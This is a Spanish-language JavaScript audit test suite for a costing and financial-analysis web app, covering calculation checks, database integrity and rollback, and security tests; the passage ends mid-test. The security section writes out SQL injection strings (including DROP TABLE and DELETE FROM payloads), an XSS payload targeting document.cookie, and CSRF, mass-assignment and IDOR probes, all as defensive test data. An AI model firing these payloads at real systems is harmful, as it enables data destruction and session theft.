/** Etapas 4 (cálculos), 5 (integridad de BD y rollback) y 6 (seguridad). Se ejecuta después de la suite funcional. */
import { execFileSync, spawnSync } from 'child_process';
import { readFileSync, writeFileSync } from 'fs';
import { join } from 'path';
import Decimal from '../../packages/shared/node_modules/decimal.js/decimal.mjs';
import { recalculoIndependiente } from './func-costeo.mjs';
import { API, caso, Cliente, defecto, ENV, EVID, guardar, resumen, sql, sql1, sqlError, totp, RAIZ } from './lib.mjs';

const D = (x) => new Decimal(String(x));
const ctxF = JSON.parse(readFileSync(join(EVID, 'contexto-funcional.json'), 'utf8'));
const A = new Cliente('admin-tecnica');
{
  const l = await A.post('/auth/login', { email: 'admin@auditoria.test', password: 'Auditoria-Admin-2026' });
  let v = await A.post('/auth/mfa/verificar', { token: l.body.token, codigo: totp(ctxF.secretos.admin, 1) });
  if (v.status !== 200) v = await A.post('/auth/mfa/verificar', { token: l.body.token, codigo: totp(ctxF.secretos.admin, 0) });
  if (v.status !== 200) throw new Error(`login admin: ${resumen(v)}`);
}
const un = ctxF.un;
const B = ctxF.bases;
const comp = async (cod, desc, costo, moneda = 'PYG', tipo = 'BIEN') =>
  (await A.post('/componentes', { codigoComponente: cod, descripcion: desc, tipoComponente: tipo, modoCosto: tipo === 'SERVICIO' ? 'DIRECTO' : undefined, costoUnitarioReferencia: costo, monedaReferencia: moneda, idUnidadMedida: un.u })).body.id;
const salida = {};

// ============================================================ ETAPA 4: CÁLCULOS
const M4 = 'Cálculos económicos';
const fg = await comp('CAL-FG50G', 'FortiGate 50G (caso controlado)', '5000000');
const fc = await comp('CAL-FC3Y', 'FortiCare 3 años (caso controlado)', '2000000');
const sw = await comp('CAL-SW124F', 'Switch 124F (caso controlado)', '3000000');
const inst = await comp('CAL-INST', 'Servicio de instalación (caso controlado)', '1500000', 'PYG', 'SERVICIO');
const proyCal = (await A.post('/proyectos', { idEmpresa: ctxF.e1, nombre: 'Caso controlado de cálculo' })).body.id;

async function armarCaso(tc) {
  const pl = (await A.post(`/proyectos/${proyCal}/planillas`, { nombre: `Caso controlado TC ${tc}`, tipoCambio: String(tc) })).body.id;
  const i1 = (await A.post(`/planillas/${pl}/items`, { descripcion: 'Ítem 001' })).body.items[0].id;
  await A.post(`/items/${i1}/componentes`, { idComponente: fg, cantidad: '1' });
  await A.post(`/items/${i1}/componentes`, { idComponente: fc, cantidad: '1' });
  const i2 = (await A.post(`/planillas/${pl}/items`, { descripcion: 'Ítem 002' })).body.items[1].id;
  await A.post(`/items/${i2}/componentes`, { idComponente: sw, cantidad: '2' });
  const i3 = (await A.post(`/planillas/${pl}/items`, { descripcion: 'Ítem 003' })).body.items[2].id;
  await A.post(`/items/${i3}/componentes`, { idComponente: inst, cantidad: '1' });
  return pl;
}
/**
 * Caso controlado con las reglas de la reingeniería: la planilla es costo de ejecución (₲14.500.000 con IVA);
 * el análisis toma un presupuesto de ₲110.000.000 con IVA: AI 1,5 % s/ bruto, AE 20 % s/ neto,
 * pólizas de oferta (5 % × 0,7 %) y fiel cumplimiento (30 % × 0,4 %) s/ bruto, renta 10 % s/ resultado.
 */
const tiposPoliza = (await A.get('/finanzas/tipos-poliza')).body;
async function analisisControlado(pl, tc) {
  const a = (await A.post(`/proyectos/${proyCal}/analisis`, { idPlanilla: pl, nombreEscenario: `Caso controlado TC ${tc}`, modoCalculo: 'PRESUPUESTO_CLIENTE', presupuestoCliente: '110000000', moneda: 'PYG', tipoCambio: String(tc) })).body.id;
  await A.patch(`/analisis/${a}/configuracion`, { porcentajeAdminInterno: '1.5', porcentajeAdminExterno: '20', tasaIva: '10', tratamientoCredito: 'SEGUN_COMPONENTES', rentaAplica: true, tasaRenta: '10', retencionIvaAplica: false, retencionDncpAplica: false, criterioUtilidad: 'NETO_SOBRE_PRECIO_NETO', porcentajeUtilidadDeseada: '35' });
  for (const [cod, b, t] of [['MANTENIMIENTO_OFERTA', '5', '0.7'], ['FIEL_CUMPLIMIENTO', '30', '0.4']]) {
    await A.post(`/analisis/${a}/polizas`, { idTipoPoliza: tiposPoliza.find((x) => x.codigo === cod).id, modalidadCalculo: 'PCT_PRECIO_BRUTO', porcentajeBaseAsegurada: b, tarifaAseguradora: t });
  }
  return a;
}
const plTc1 = await armarCaso(1);
const plTc = await armarCaso(7350);
const anTc1 = await analisisControlado(plTc1, 1);
const anTc = await analisisControlado(plTc, 7350);
salida.casoControlado = { proyecto: proyCal, planillaTc1: plTc1, planillaTc7350: plTc, analisisTc1: anTc1, analisisTc7350: anTc };
const resultado = (id) => sql(`SELECT precio_venta_neto, costo_proyecto, costo_economico, costo_administrativo_interno, costo_administrativo_externo, costo_polizas, utilidad_antes_impuestos, impuestos_definitivos, utilidad_despues_impuestos FROM resultado_financiero WHERE id_analisis=:'p1'`, id)[0];

await caso('M01', M4, 'Caso controlado (reingeniería)', 'Caso controlado con TC = 1 (importes en guaraníes sin conversión)', 'Planilla 14.500.000 (solo ejecución). Análisis s/ presupuesto 110.000.000: PVN 100.000.000; AI 1.650.000; AE 20.000.000; pólizas 38.500 + 132.000; resultado 63.679.500; renta 6.367.950; utilidad 57.311.550', async (v) => {
  const p = (await A.get(`/planillas/${plTc1}`)).body;
  const items = p.items.map((i) => D(i.costoTotal).toFixed(0)).join(',');
  const bd = sql(`SELECT costo_componentes, costo_gestiones + costo_administrativo_externo + costo_administrativo_interno, costo_total, costo_total_local, iva_incluido FROM planilla_costo WHERE id_planilla=:'p1'`, plTc1)[0];
  v(items === '7000000,6000000,1500000', `ítems ${items}`);
  v(D(p.costoTotal).eq(14500000) && D(bd[2]).eq(14500000) && D(bd[1]).eq(0) && bd[3] === '14500000', `planilla API ${p.costoTotal} / BD ${bd[2]} / administración en planilla ${bd[1]}`);
  // Cálculo independiente (no usa el motor de la aplicación)
  const pvb = D(110000000);
  const pvn = pvb.div(1.1);
  const ai = pvb.mul(0.015);
  const ae = pvn.mul(0.2);
  const pol = pvb.mul(0.05).mul(0.007).add(pvb.mul(0.3).mul(0.004));
  const rai = pvn.sub(14500000).sub(ai).sub(ae).sub(pol);
  const ir = rai.mul(0.1);
  const un = rai.sub(ir);
  const r = resultado(anTc1);
  const api = (await A.get(`/analisis/${anTc1}`)).body.resultado;
  const esperado = [pvn, D(14500000), D(14500000), ai, ae, pol, rai, ir, un].map((x) => x.toDecimalPlaces(4).toFixed(4));
  v(r.map((x) => D(x).toFixed(4)).join('|') === esperado.join('|'), `BD ${r.join('|')} / independiente ${esperado.join('|')}`);
  v(D(api.utilidadDespuesImpuestos).eq(un) && D(api.precioVentaNeto).eq(pvn), `API ${api.utilidadDespuesImpuestos}`);
  return { obtenido: `planilla ${bd[2]} (IVA incluido ${bd[4]}); PVN ${r[0]}; AI ${r[3]}; AE ${r[4]}; pólizas ${r[5]}; resultado ${r[6]}; renta ${r[7]}; utilidad ${r[8]} = independiente ${un}`, evidencia: `planilla ${plTc1}, análisis ${anTc1}` };
});

await caso('M02', M4, 'Caso controlado (reingeniería)', 'Caso controlado con TC = 7.350 (planilla en USD, análisis en ₲)', 'Costo del proyecto en ₲ = 14.500.000 (± 2 ₲ por conversión); misma utilidad que con TC 1 (± 2 ₲)', async (v) => {
  const p = (await A.get(`/planillas/${plTc}`)).body;
  const ind = recalculoIndependiente(plTc);
  const r = resultado(anTc);
  const r1 = resultado(anTc1);
  const dif = D(r[1]).sub(14500000);
  const difUn = D(r[8]).sub(r1[8]);
  v(ind.consistente && D(p.costoTotal).eq(ind.totalBD), `planilla API = BD = independiente (${p.costoTotal})`);
  v(dif.abs().lte(2) && difUn.abs().lte(2), `diferencia de costo ${dif} ₲; de utilidad ${difUn} ₲`);
  salida.difConversion = dif.toString();
  return { obtenido: `planilla USD ${p.costoTotal}; costo en ₲ ${r[1]} (diferencia ${dif}); utilidad ${r[8]} (vs TC 1: ${difUn})`, evidencia: JSON.stringify(ind) };
});

// Valores límite sobre un borrador
const plLim = (await A.post(`/proyectos/${proyCal}/planillas`, { nombre: 'Valores límite', tipoCambio: '7350' })).body.id;
const itLim = (await A.post(`/planillas/${plLim}/items`, { descripcion: 'Límites' })).body.items[0].id;
const usd = await comp('CAL-USD', 'Componente en USD', '1234.567891', 'USD');
const lim = await A.post(`/items/${itLim}/componentes`, { idComponente: usd, cantidad: '2.5' });
const lineaLim = lim.body.items[0].componentes[0].id;
await caso('M03', M4, 'Redondeo', 'Cantidades y costos con decimales', '2,5 × 1.234,567891 = 3.086,4197275 → 3.086,4197 (half-up, 4 decimales)', async (v) => {
  const t = sql1(`SELECT costo_total FROM item_componente WHERE id_item_componente=:'p1'`, lineaLim);
  v(t === '3086.4197', t);
  return { obtenido: t };
});
await caso('M04', M4, 'Redondeo', 'Redondeo monetario half-up y precisión exacta', '0,00005 → 0,0001; 3 × 0,1 = 0,3000 exacto; 1/3 de PYG a 6 decimales', async (v) => {
  const r1 = await A.patch(`/item-componentes/${lineaLim}`, { cantidad: '1', costoUnitarioOriginal: '0.00005', monedaOriginal: 'USD' });
  const t1 = sql1(`SELECT costo_total FROM item_componente WHERE id_item_componente=:'p1'`, lineaLim);
  await A.patch(`/item-componentes/${lineaLim}`, { cantidad: '3', costoUnitarioOriginal: '0.1' });
  const t2 = sql1(`SELECT costo_total FROM item_componente WHERE id_item_componente=:'p1'`, lineaLim);
  await A.patch(`/item-componentes/${lineaLim}`, { cantidad: '1', costoUnitarioOriginal: '1', monedaOriginal: 'PYG' });
  const t3 = sql1(`SELECT costo_unitario_snapshot FROM item_componente WHERE id_item_componente=:'p1'`, lineaLim);
  v(r1.status === 200 && t1 === '0.0001' && t2 === '0.3000' && t3 === '0.000136', `${t1} / ${t2} / ${t3}`);
  return { obtenido: `${t1}; ${t2}; 1 ₲ = ${t3} USD (1/7350 = 0,000136054…)` };
});
await caso('M05', M4, 'Validación', 'Cantidad cero, negativa y nula', '400 y sin cambios', async (v) => {
  const antes = sql1(`SELECT cantidad FROM item_componente WHERE id_item_componente=:'p1'`, lineaLim);
  const r = [];
  for (const c of ['0', '-1', null, '', 'abc', '1e3']) r.push((await A.patch(`/item-componentes/${lineaLim}`, { cantidad: c })).status);
  const nuevo = [];
  for (const c of ['0', '-2']) nuevo.push((await A.post(`/items/${itLim}/componentes`, { idComponente: usd, cantidad: c })).status);
  v(r.every((s) => s === 400) && nuevo.every((s) => s === 400) && sql1(`SELECT cantidad FROM item_componente WHERE id_item_componente=:'p1'`, lineaLim) === antes, `${r.join(',')} / ${nuevo.join(',')}`);
  return { obtenido: `edición ${r.join(',')}; alta ${nuevo.join(',')}` };
});
await caso('M06', M4, 'Validación', 'Costos negativos, con más de 6 decimales y porcentajes > 100 %', '400', async (v) => {
  const a = (await A.patch(`/item-componentes/${lineaLim}`, { costoUnitarioOriginal: '-1' })).status;
  const b = (await A.patch(`/item-componentes/${lineaLim}`, { costoUnitarioOriginal: '1.1234567' })).status;
  const c = (await A.patch(`/analisis/${anTc1}/configuracion`, { porcentajeAdminExterno: '150' })).status;
  const d = (await A.post('/componentes', { codigoComponente: 'NEG', descripcion: 'x', tipoComponente: 'BIEN', costoUnitarioReferencia: '-5', idUnidadMedida: un.u })).status;
  v([a, b, c, d].every((s) => s === 400), `${a},${b},${c},${d}`);
  return { obtenido: `${a},${b},${c},${d}` };
});
await caso('M07', M4, 'Robustez', 'Valores extremadamente elevados', 'Rechazo controlado (400/422) sin errores 500 ni datos parciales', async (v) => {
  const n0 = sql1(`SELECT count(*) FROM item_componente WHERE id_item=:'p1'`, itLim);
  const rev0 = sql1(`SELECT revision FROM planilla_costo WHERE id_planilla=:'p1'`, plLim);
  const pruebas = [
    ['cantidad 10^12', await A.patch(`/item-componentes/${lineaLim}`, { cantidad: '1000000000000' })],
    ['costo 10^13 USD', await A.patch(`/item-componentes/${lineaLim}`, { cantidad: '1', costoUnitarioOriginal: '10000000000000', monedaOriginal: 'USD' })],
    ['cantidad 9.999.999.999 × costo 999.999.999.999', await A.patch(`/item-componentes/${lineaLim}`, { cantidad: '9999999999', costoUnitarioOriginal: '999999999999' })],
    ['componente costo 10^15', await A.post('/componentes', { codigoComponente: 'ENORME', descripcion: 'x', tipoComponente: 'BIEN', costoUnitarioReferencia: '1000000000000000', idUnidadMedida: un.u })],
    ['tipo de cambio 10^12', await A.patch(`/planillas/${plLim}`, { tipoCambio: '1000000000000' })],
  ];
  const r500 = pruebas.filter(([, r]) => r.status >= 500);
  const n1 = sql1(`SELECT count(*) FROM item_componente WHERE id_item=:'p1'`, itLim);
  v(!r500.length, `respuestas 500: ${r500.map(([n, r]) => `${n} → ${r.status} ${r.body.message}`).join(' | ')}`);
  v(n0 === n1 && recalculoIndependiente(plLim).consistente, 'sin datos parciales');
  const d = r500.length
    ? defecto({
        codigo: 'D-M07',
        modulo: M4,
        titulo: 'Valores numéricos fuera de rango producen error 500 en lugar de un rechazo de validación',
        descripcion: 'Las validaciones de entrada no limitan la magnitud de cantidades, costos y tipo de cambio. Al superar la precisión de las columnas NUMERIC, PostgreSQL rechaza la operación (la transacción se revierte correctamente) pero la API responde 500 "Error interno del servidor" sin indicar el campo.',
        pasos: pruebas.filter(([, r]) => r.status >= 500).map(([n]) => n).join('; '),
        esperado: '400 con mensaje de validación por campo (máximos documentados)',
        obtenido: r500.map(([n, r]) => `${n}: ${r.status}`).join('; '),
        evidencia: `revisión de la planilla antes ${rev0}, después ${sql1(`SELECT revision FROM planilla_costo WHERE id_planilla=:'p1'`, plLim)}; filas ${n0}→${n1} (sin datos parciales)`,
        severidad: 'MEDIO',
        prioridad: 'Media',
        impacto: 'El usuario recibe un error genérico; los registros de errores se llenan; no hay corrupción de datos.',
        recomendacion: 'Agregar máximos en los esquemas Zod acordes a NUMERIC(14,4)/(18,6)/(18,4) y mapear el error 22003 de PostgreSQL a 422.',
      })
    : null;
  return { obtenido: pruebas.map(([n, r]) => `${n}: ${r.status}`).join('; '), defectos: d ? [d] : [] };
});
await caso('M08', M4, 'Reglas', 'Documentación de reglas de validación y redondeo', 'Reglas observadas', async () => ({
  obtenido:
    'Unitario PYG→USD: costo / TC redondeado half-up a 6 decimales. Línea: cantidad × unitario a 4 decimales. Ítem: suma de líneas. Componentes: suma de ítems ACTIVOS. Porcentajes: base (4 dec.) × % / 100 a 4 decimales. Orden de evaluación gestiones → externos → internos. Total local ₲: total USD × TC a 0 decimales. Cantidad > 0 (máx. 4 dec.); costos ≥ 0 (máx. 6 dec.); porcentaje 0–100 (máx. 6 dec.); TC > 0 (máx. 4 dec.); sin máximo de magnitud (ver D-M07).',
}));

// ============================================================ ETAPA 5: BASE DE DATOS
const M5 = 'Integridad de base de datos';
const consultas = [
  ['BD01', 'Proyectos sin empresa', 'SELECT count(*) FROM proyecto p LEFT JOIN empresa e USING(id_empresa) WHERE e.id_empresa IS NULL'],
  ['BD02', 'Planillas sin proyecto', 'SELECT count(*) FROM planilla_costo pc LEFT JOIN proyecto p USING(id_proyecto) WHERE p.id_proyecto IS NULL'],
  ['BD03', 'Ítems sin planilla / líneas sin ítem / desglose sin línea', `SELECT (SELECT count(*) FROM costo_item ci LEFT JOIN planilla_costo pc USING(id_planilla) WHERE pc.id_planilla IS NULL) + (SELECT count(*) FROM item_componente ic LEFT JOIN costo_item ci USING(id_item) WHERE ci.id_item IS NULL) + (SELECT count(*) FROM item_componente_recurso r LEFT JOIN item_componente ic USING(id_item_componente) WHERE ic.id_item_componente IS NULL)`],
  ['BD04', 'Líneas de planilla que referencian componentes inexistentes', 'SELECT count(*) FROM item_componente ic LEFT JOIN componente c USING(id_componente) WHERE c.id_componente IS NULL'],
  ['BD05', 'Códigos de componente duplicados (sin distinguir mayúsculas)', 'SELECT count(*) FROM (SELECT upper(codigo_componente) FROM componente GROUP BY 1 HAVING count(*)>1) t'],
  ['BD06', 'Relaciones duplicadas usuario-rol-proyecto / servicio-recurso', `SELECT (SELECT count(*) FROM (SELECT 1 FROM proyecto_usuario GROUP BY id_proyecto,id_usuario,id_rol HAVING count(*)>1) a) + (SELECT count(*) FROM (SELECT 1 FROM servicio_recurso GROUP BY id_servicio,id_recurso,id_recurso_interno HAVING count(*)>1) b)`],
  ['BD07', 'Versiones duplicadas o no consecutivas', `SELECT (SELECT count(*) FROM (SELECT 1 FROM planilla_costo GROUP BY id_proyecto,codigo_planilla,version HAVING count(*)>1) a) + (SELECT count(*) FROM planilla_costo v JOIN planilla_costo p ON p.id_planilla=v.id_version_anterior WHERE p.version+1<>v.version OR p.codigo_planilla<>v.codigo_planilla)`],
  ['BD08', 'Más de una versión abierta o aprobada por serie', `SELECT count(*) FROM (SELECT id_proyecto,codigo_planilla FROM planilla_costo GROUP BY 1,2 HAVING count(*) FILTER (WHERE estado IN ('BORRADOR','EN_REVISION'))>1 OR count(*) FILTER (WHERE estado='APROBADA')>1) t`],
  ['BD09', 'Relaciones servicio-recurso inválidas (ciclos o servicio no POR_RECURSOS)', `WITH RECURSIVE r(raiz, id, prof) AS (SELECT id_servicio, id_recurso, 1 FROM servicio_recurso UNION ALL SELECT r.raiz, sr.id_recurso, prof+1 FROM r JOIN servicio_recurso sr ON sr.id_servicio=r.id WHERE prof<25) SELECT (SELECT count(*) FROM r WHERE raiz=id) + (SELECT count(*) FROM servicio_recurso sr JOIN componente c ON c.id_componente=sr.id_servicio WHERE c.modo_costo IS DISTINCT FROM 'POR_RECURSOS')`],
  ['BD10', 'Planillas aprobadas/reemplazadas sin aprobador o anuladas sin motivo', `SELECT count(*) FROM planilla_costo WHERE (estado IN ('APROBADA','REEMPLAZADA') AND (aprobado_por IS NULL OR fecha_aprobacion IS NULL)) OR (estado='ANULADA' AND coalesce(motivo_anulacion,'')='')`],
  ['BD11', 'Planillas cuyo historial de auditoría no registra su creación', `SELECT count(*) FROM planilla_costo pc WHERE NOT EXISTS (SELECT 1 FROM auditoria a WHERE a.entidad='PLANILLA_COSTO' AND a.id_registro=pc.id_planilla::text AND a.accion IN ('CREAR','NUEVA_VERSION','DUPLICAR'))`],
  ['BD12', 'Cambios de precio del catálogo sin fila en historial_precio', `SELECT count(*) FROM componente c WHERE c.costo_unitario_referencia > 0 AND NOT EXISTS (SELECT 1 FROM historial_precio h WHERE h.id_componente=c.id_componente AND h.id_distribuidor IS NULL AND h.costo_nuevo=c.costo_unitario_referencia)`],
];
for (const [id, d, q] of consultas) {
  await caso(id, M5, 'Integridad', d, '0 registros', async (v) => {
    const n = sql1(q);
    v(n === '0', `${n} registro(s)`);
    return { obtenido: `${n}`, evidencia: q };
  });
}
await caso('BD13', M5, 'Consistencia de costos', 'Totales consistentes en TODAS las planillas (recálculo independiente)', 'Sin inconsistencias', async (v) => {
  const ids = sql('SELECT id_planilla FROM planilla_costo').map((x) => x[0]);
  const mal = ids.map((id) => [id, recalculoIndependiente(id)]).filter(([, r]) => !r.consistente || r.localBD !== r.localCalc);
  v(!mal.length, JSON.stringify(mal).slice(0, 300));
  return { obtenido: `${ids.length} planillas; inconsistentes ${mal.length}` };
});
await caso('BD14', M5, 'Restricciones', 'Restricciones e índices declarados', 'FK, CHECK, únicos, triggers e índices presentes', async (v) => {
  const fk = sql1(`SELECT count(*) FROM pg_constraint WHERE contype='f' AND connamespace='public'::regnamespace`);
  const ck = sql1(`SELECT count(*) FROM pg_constraint WHERE contype='c' AND connamespace='public'::regnamespace`);
  const un = sql1(`SELECT count(*) FROM pg_indexes WHERE schemaname='public' AND indexdef ILIKE 'CREATE UNIQUE%'`);
  const tr = sql1(`SELECT count(*) FROM pg_trigger WHERE NOT tgisinternal`);
  const ix = sql1(`SELECT count(*) FROM pg_indexes WHERE schemaname='public'`);
  const sinIndiceFk = sql1(`SELECT count(*) FROM pg_constraint c WHERE contype='f' AND connamespace='public'::regnamespace AND NOT EXISTS (SELECT 1 FROM pg_index i WHERE i.indrelid=c.conrelid AND (i.indkey::int2[])[0]=c.conkey[1])`);
  salida.fkSinIndice = sql(`SELECT conrelid::regclass, conname FROM pg_constraint c WHERE contype='f' AND connamespace='public'::regnamespace AND NOT EXISTS (SELECT 1 FROM pg_index i WHERE i.indrelid=c.conrelid AND (i.indkey::int2[])[0]=c.conkey[1])`).map((x) => x.join('.'));
  v(Number(fk) > 30 && Number(ck) > 25 && Number(tr) >= 15, `FK ${fk}, CHECK ${ck}, únicos ${un}, triggers ${tr}, índices ${ix}`);
  return { obtenido: `FK ${fk}; CHECK ${ck}; únicos ${un}; triggers ${tr}; índices ${ix}; FK sin índice inicial ${sinIndiceFk}`, evidencia: salida.fkSinIndice.join(', ') };
});
// Rollback ante errores en operaciones económicas
const proySinVenta = (await A.post('/proyectos', { idEmpresa: ctxF.e1, nombre: 'Rollback' })).body.id;
const plRb = (await A.post(`/proyectos/${proySinVenta}/planillas`, { nombre: 'Rollback' })).body.id;
const itRb = (await A.post(`/planillas/${plRb}/items`, { descripcion: 'Rollback' })).body.items[0].id;
await A.post(`/items/${itRb}/componentes`, { idComponente: usd, cantidad: '1' });
await caso('BD15', M5, 'Transacciones', 'Error de cálculo después de insertar (base sin monto referencial) → rollback', '422; sin fila nueva; revisión y totales sin cambio', async (v) => {
  const antes = sql(`SELECT revision, costo_total, (SELECT count(*) FROM costo_administrativo WHERE id_planilla=:'p1') FROM planilla_costo WHERE id_planilla=:'p1'`, plRb)[0].join('|');
  const r = await A.post(`/planillas/${plRb}/costos-admin`, { categoria: 'GESTION', descripcion: 'Póliza', tipoCalculo: 'PORCENTAJE', porcentaje: '2', idBaseCalculo: B.MONTO_REFERENCIAL_VENTA });
  const despues = sql(`SELECT revision, costo_total, (SELECT count(*) FROM costo_administrativo WHERE id_planilla=:'p1') FROM planilla_costo WHERE id_planilla=:'p1'`, plRb)[0].join('|');
  v(r.status === 422 && antes === despues, `${r.status}; ${antes} → ${despues}`);
  return { obtenido: `${resumen(r)}; estado ${antes} → ${despues}` };
});
await caso('BD16', M5, 'Transacciones', 'Error de base de datos a mitad de operación (desbordamiento numérico) → rollback', 'Sin datos parciales', async (v) => {
  const antes = sql(`SELECT revision, costo_total FROM planilla_costo WHERE id_planilla=:'p1'`, plRb)[0].join('|');
  const lin = sql1(`SELECT id_item_componente FROM item_componente WHERE id_item=:'p1'`, itRb);
  const r = await A.patch(`/item-componentes/${lin}`, { cantidad: '9999999999', costoUnitarioOriginal: '999999999999' });
  const despues = sql(`SELECT revision, costo_total FROM planilla_costo WHERE id_planilla=:'p1'`, plRb)[0].join('|');
  const linea = sql(`SELECT cantidad, costo_unitario_original FROM item_componente WHERE id_item_componente=:'p1'`, lin)[0].join('|');
  v(antes === despues && linea === '1.0000|1234.567891', `planilla ${antes}→${despues}; línea ${linea}`);
  return { obtenido: `HTTP ${r.status}; planilla ${antes} → ${despues}; línea ${linea}` };
});
await caso('BD17', M5, 'Transacciones', 'Importación con fila que falla en la BD → todo o nada', 'Ninguna fila importada', async (v) => {
  const csv = 'codigo,descripcion,tipo,costo_referencia,moneda,unidad\nRB-OK-1,Válido,BIEN,10,USD,u\nRB-OK-2,Válido,BIEN,20,USD,u\nRB-MAL,Desborda,BIEN,10000000000000,USD,u\n';
  const fd = new FormData();
  fd.append('archivo', new Blob([csv]), 'rb.csv');
  const r = await A.post('/componentes/importar?confirmar=true', fd);
  const n = sql1(`SELECT count(*) FROM componente WHERE codigo_componente LIKE 'RB-%'`);
  v(n === '0', `filas importadas ${n}`);
  return { obtenido: `HTTP ${r.status} "${r.body.message}"; filas importadas ${n}` };
});

// ============================================================ ETAPA 6: SEGURIDAD
const M6 = 'Seguridad';
await caso('S01', M6, 'Inyección SQL', 'Inyección SQL en búsqueda, filtros y ordenamiento', 'Sin errores 500, sin resultados anómalos, BD intacta', async (v) => {
  const n0 = sql1('SELECT count(*) FROM componente');
  const pruebas = [
    `/componentes?q=${encodeURIComponent("' OR 1=1 --")}`,
    `/trazabilidad/componentes?q=${encodeURIComponent("%' OR '1'='1")}`,
    `/proyectos?sort=${encodeURIComponent('password_hash; DROP TABLE empresa;--')}`,
    `/auditoria?entidad=${encodeURIComponent("' OR 1=1--")}`,
    `/componentes?idMarca=${encodeURIComponent('1 OR 1=1')}`,
    `/empresas?q=${encodeURIComponent("'; DELETE FROM empresa; --")}`,
  ];
  const res = [];
  for (const u of pruebas) {
    const r = await A.get(u);
    res.push(`${r.status}:${r.body?.total ?? (Array.isArray(r.body) ? r.body.length : '')}`);
  }
  v(!res.some((x) => x.startsWith('5')) && sql1('SELECT count(*) FROM componente') === n0 && sql1('SELECT count(*) FROM empresa') !== '0', res.join(' '));
  return { obtenido: res.join(' ; ') };
});
await caso('S02', M6, 'XSS', 'Almacenamiento de contenido HTML/JS', 'Se guarda como texto; la UI lo escapa (verificado en suite UI)', async (v) => {
  const r = await A.post('/empresas', { razonSocial: '<img src=x onerror=alert(document.cookie)> XSS SA', ruc: '80777777-7' });
  salida.empresaXss = r.body.id;
  v(r.status === 201 && r.body.razonSocial.startsWith('<img'), 'almacenado literalmente');
  return { obtenido: `id ${r.body.id}; ejecución en navegador evaluada en UI-XSS` };
});
await caso('S03', M6, 'CSRF', 'Solicitudes con cookie sin cabecera anti-CSRF o con Origin ajeno', '403', async (v) => {
  const c = new Cliente('csrf');
  c.cookies = A.cookies;
  c.csrf = false;
  const r = await c.post('/empresas', { razonSocial: 'CSRF', ruc: '80666666-6' });
  const r2 = await c.req('POST', '/empresas', { razonSocial: 'CSRF', ruc: '80666666-6' }, { headers: { 'content-type': 'text/plain' } });
  v(r.status === 403 && r2.status === 403, `${r.status}/${r2.status}`);
  return { obtenido: `${r.status} / text/plain ${r2.status}` };
});
await caso('S04', M6, 'Sesiones', 'Atributos de cookies de sesión', 'HttpOnly, SameSite=Strict; Secure en producción', async (v) => {
  const c = new Cliente('cookies');
  const l = await c.post('/auth/login', { email: 'ger@auditoria.test', password: 'Definitiva-Audit-2026' });
  const r = await c.post('/auth/mfa/verificar', { token: l.body.token, codigo: totp(ctxF.secretos.ger, 1) });
  const ck = r.setCookie;
  const ok = ck.length === 2 && ck.every((x) => /HttpOnly/i.test(x) && /SameSite=Strict/i.test(x));
  v(ok, ck.map((x) => x.replace(/=[^;]+/, '=…')).join(' || '));
  return { obtenido: ck.map((x) => x.replace(/=[^;]+/, '=…')).join(' || '), evidencia: 'Secure ausente porque el entorno de prueba usa COOKIE_SECURE=false (HTTP). El instalador también genera COOKIE_SECURE=false.' };
});
await caso('S05', M6, 'Cabeceras', 'Cabeceras de seguridad HTTP (API)', 'nosniff, X-Frame-Options, sin X-Powered-By; CSP', async (v) => {
  const r = await fetch(`${API}/salud`);
  const h = Object.fromEntries(['x-content-type-options', 'x-frame-options', 'x-powered-by', 'content-security-policy', 'strict-transport-security'].map((k) => [k, r.headers.get(k)]));
  v(h['x-content-type-options'] === 'nosniff' && h['x-frame-options'] === 'DENY' && !h['x-powered-by'], JSON.stringify(h));
  return { obtenido: JSON.stringify(h), evidencia: 'Sin Content-Security-Policy ni HSTS (ver informe de seguridad).' };
});
await caso('S06', M6, 'Exposición', 'Documentación Swagger expuesta en producción', 'No accesible públicamente en producción', async (v) => {
  const r = await fetch(`${API}/docs`);
  const expuesta = r.status === 200;
  v(!expuesta, `GET /api/docs → ${r.status} sin autenticación`);
  const d = expuesta
    ? defecto({
        codigo: 'D-S06',
        modulo: M6,
        titulo: 'Swagger (/api/docs) accesible sin autenticación en modo producción',
        descripcion: 'La documentación completa de la API (rutas, esquemas, permisos) se publica sin autenticación con NODE_ENV=production.',
        pasos: 'GET /api/docs sin sesión',
        esperado: 'Deshabilitada en producción o protegida',
        obtenido: `HTTP ${r.status}`,
        severidad: 'BAJO',
        prioridad: 'Media',
        impacto: 'Facilita el reconocimiento de la superficie de ataque.',
        recomendacion: 'Montar Swagger solo si NODE_ENV !== production o tras autenticación.',
      })
    : null;
  return { obtenido: `HTTP ${r.status}`, defectos: d ? [d] : [] };
});
await caso('S07', M6, 'Asignación masiva', 'Campos no permitidos en el cuerpo (mass assignment)', 'Ignorados: totales, autor, hash, estado de planilla', async (v) => {
  const pl = ctxF.plI;
  const antes = sql(`SELECT costo_total, creado_por, estado FROM planilla_costo WHERE id_planilla=:'p1'`, pl)[0].join('|');
  await A.patch(`/planillas/${pl}`, { costoTotal: '1', creadoPor: 999, estado: 'APROBADA', nombre: 'Planilla I' });
  const despues = sql(`SELECT costo_total, creado_por, estado FROM planilla_costo WHERE id_planilla=:'p1'`, pl)[0].join('|');
  const hash0 = sql1(`SELECT password_hash FROM usuario WHERE id_usuario=:'p1'`, ctxF.u.sin);
  await A.patch(`/usuarios/${ctxF.u.sin}`, { passwordHash: 'x', email: 'cambiado@x.test', mfaHabilitado: false });
  const u = sql(`SELECT password_hash = :'p2', email, mfa_habilitado FROM usuario WHERE id_usuario=:'p1'`, ctxF.u.sin, hash0)[0].join('|');
  v(antes === despues && u === 't|sin@auditoria.test|t', `planilla ${antes}→${despues}; usuario ${u}`);
  return { obtenido: `planilla sin cambios; usuario ${u}` };
});
await caso('S08', M6, 'IDOR', 'Manipulación de identificadores en operaciones de escritura', '403 para recursos de proyectos ajenos', async (v) => {
  const ajenoItem = sql1(`SELECT ci.id_item FROM costo_item ci JOIN planilla_costo pc USING(id_planilla) WHERE pc.id_proyecto <> :'p1' AND pc.estado='BORRADOR' LIMIT 1`, ctxF.p1);
  // Recursos del análisis financiero de un proyecto ajeno (el caso controlado)
  const ajenaPoliza = sql1(`SELECT id_analisis_poliza FROM analisis_poliza WHERE id_analisis=:'p1' LIMIT 1`, anTc1);
  const pre = new Cliente('pre-idor');
  const l = await pre.post('/auth/login', { email: 'pre@auditoria.test', password: 'Definitiva-Audit-2026' });
  await pre.post('/auth/mfa/verificar', { token: l.body.token, codigo: totp(ctxF.secretos.pre, 1) });
  const r = [
    (await pre.patch(`/items/${ajenoItem}`, { descripcion: 'IDOR' })).status,
